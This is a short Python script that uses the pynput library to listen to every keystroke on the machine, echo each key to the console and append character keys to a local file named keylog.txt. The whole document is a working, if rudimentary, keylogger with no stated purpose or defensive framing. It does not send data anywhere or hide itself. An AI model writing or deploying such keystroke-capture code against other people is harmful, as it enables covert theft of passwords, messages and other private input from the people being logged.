from pynput import keyboard
def on_press(key):
    print(f'Key {key} pressed')
    with open("keylog.txt", "a") as log_file:
        try:
            char = key.char
            log_file.write(char)
        except:
            print(f'Error: {key} is not a character key')

if __name__ == "__main__":
    listener = keyboard.Listener(on_press=on_press)
    listener.start()
    input()